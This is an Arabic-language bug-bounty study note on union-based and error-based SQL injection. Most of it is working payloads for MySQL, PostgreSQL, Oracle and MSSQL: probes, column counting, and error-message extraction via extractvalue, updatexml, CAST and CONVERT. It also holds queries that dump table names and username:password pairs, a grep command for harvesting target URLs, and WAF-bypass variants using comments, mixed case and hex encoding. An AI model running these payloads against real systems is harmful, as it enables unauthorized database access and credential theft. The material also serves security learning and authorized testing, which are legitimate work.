> 🧭 **Obsidian Navigation**: [[README|🏠 الرئيسية]] / [[07-server-side-vulnerabilities/README|🖥️ ثغرات جانب الخادم]] / [[07-server-side-vulnerabilities/02-sql-and-nosql-injection/README|📁 02-sql-and-nosql-injection]]

---

# 📊 الحقن المباشر والقائم على الأخطاء (Union & Error-Based SQLi)

> **المرحلة**: 07.2 | **الخطورة**: Critical | **متوسط المكافأة**: $2,500 - $10,000

---

## ⚡ فحص سريع في 60 ثانية

### 1. حقن رمز الاقتباس والتسبب في خطأ (Error-Based):
أضف `'` أو `"` أو `\` إلى أي معامل (معامل URL، بحث، أو قيمة JSON):
```
/products?category=Gifts'
```
- إذا ظهر خطأ في الاستجابة مثل: `You have an error in your SQL syntax` أو `ORA-01756` أو `pg_query() error`، فالثغرة موجودة مؤكداً!

### 2. تحديد عدد الأعمدة باستخدام UNION:
```sql
' UNION SELECT NULL-- -
' UNION SELECT NULL, NULL-- -
' UNION SELECT NULL, NULL, NULL-- -
```
استمر في إضافة `NULL` حتى يتوقف الخطأ ويعود الموقع للعمل بشكل طبيعي.

### 3. استخراج البيانات:
إذا كان هناك 3 أعمدة والعمود الثاني يقبل نصوصاً:
```sql
' UNION SELECT NULL, @@version, NULL-- -     -- MySQL
' UNION SELECT NULL, version(), NULL-- -     -- PostgreSQL
' UNION SELECT NULL, banner, NULL FROM v$version-- - -- Oracle
```


---

## 🔍 1. الاستطلاع الموجه لثغرات SQLi: أين تعيش وكيف تبحث عنها؟

لا تبحث عن SQLi في كل مكان عشوائياً، بل ركز على **الأماكن التي يبني فيها المبرمج استعلام قاعدة بيانات بيديه (Raw SQL Queries)** بدلاً من استخدام ORM:

1. **معاملات الترتيب والتصفية والـ Pagination (الأكثر إصابة في المواقع الحديثة!)**:
   - حتى لو كان المبرمج يستخدم Prepared Statements في `WHERE id = ?`، فإن قواعد البيانات **لا تسمح** باستخدام Prepared Statements في اسم العمود بعد كلمة `ORDER BY` أو `GROUP BY`!
   - ابحث عن: `?sort=price`, `?order_by=created_at`, `?dir=ASC`, `?column=name`.
2. **معاملات البحث والفلاتر المتعددة**:
   - `?search=`, `?q=`, `?filter=`, `?category=`, `?tag=`.
3. **حقول JSON في طلبات الـ API**:
   - `{"filter": {"status": "active"}}` أو `{"ids": [1, 2, 3]}` (توضع غالباً داخل `WHERE id IN (...)`).
4. **أمر استخراج أهداف SQLi من الروابط المجمعة**:
   ```bash
   grep -Ei "(\?|\&)(id|sort|order|order_by|dir|column|search|q|filter|category|type|item|report|view|page_id)=" all_urls_clean.txt > sqli_targets.txt
   ```

---

## 💥 2. كيفية التحقق والاستغلال خطوة بخطوة في Burp Suite

### السيناريو أ: الفحص المنطقي السريع بدون أخطاء (Math & String Concatenation)
عندما تشك في معامل رقمي أو نصي، لا تكتفِ بـ `'` فقط، بل اختبر هل قاعدة البيانات تحسب المعادلات أو تدمج النصوص:

```http
# 1. في المعاملات الرقمية (إذا رجع نفس منتج id=5 فالموقع مصاب!)
GET /api/products?id=6-1 HTTP/1.1
GET /api/products?id=5*1 HTTP/1.1

# 2. في معاملات ORDER BY (قارن ترتيب النتائج بين الحالتين)
GET /api/products?sort=(CASE WHEN (1=1) THEN price ELSE name END) HTTP/1.1
GET /api/products?sort=(CASE WHEN (1=2) THEN price ELSE name END) HTTP/1.1
```

### السيناريو ب: الاستخراج عبر Error-Based SQLi (عندما يظهر الخطأ ولكن لا ينجح UNION)
إذا كان الموقع يطبع رسالة خطأ SQL على الشاشة، يمكنك إجبار قاعدة البيانات على طباعة اسم المستخدم أو كلمة السر **داخل رسالة الخطأ نفسها**:

```sql
-- 1. MySQL (ExtractValue / UpdateXML)
' AND extractvalue(1, concat(0x7e, (SELECT version()), 0x7e))-- -
' AND updatexml(1, concat(0x7e, (SELECT user()), 0x7e), 1)-- -

-- 2. PostgreSQL (CAST Error)
' AND 1=CAST((SELECT version()) AS INT)--

-- 3. Microsoft SQL Server (CONVERT Error)
' AND 1=CONVERT(INT, (SELECT @@version))--
```

---

## 🛠️ 3. ترسانة حمولات استخراج الجداول وتجاوز WAF (Payloads & WAF Bypasses)

### أ) استخراج أسماء الجداول والأعمدة عبر UNION:
```sql
-- MySQL / PostgreSQL / MSSQL: استخراج أسماء الجداول
' UNION SELECT NULL, table_name, NULL FROM information_schema.tables WHERE table_schema=database()-- -

-- استخراج أسماء الأعمدة من جدول users
' UNION SELECT NULL, column_name, NULL FROM information_schema.columns WHERE table_name='users'-- -

-- سحب الإيميلات وكلمات السر في عمود واحد
' UNION SELECT NULL, concat(username, 0x3a, password), NULL FROM users-- -
```

### ب) حيل تجاوز الجدران النارية (WAF Bypasses):
```sql
-- 1. استبدال المسافات بالتعليقات أو الرموز الخاصة
'/**/UNION/**/SELECT/**/NULL,version(),NULL--+-
'%09UNION%0aSELECT%09NULL,user(),NULL-- -

-- 2. تغيير حالة الأحرف والتعليقات الداخلية في MySQL
'/*!50000UnIoN*//*!50000SeLeCt*/NULL,@@version,NULL-- -

-- 3. تمويه الكلمات المحجوزة بترميز Hex بدلاً من علامات الاقتباس
-- (مثلاً كلمة 'users' بالـ Hex هي 0x7573657273)
' UNION SELECT NULL, column_name, NULL FROM information_schema.columns WHERE table_name=0x7573657273-- -
```
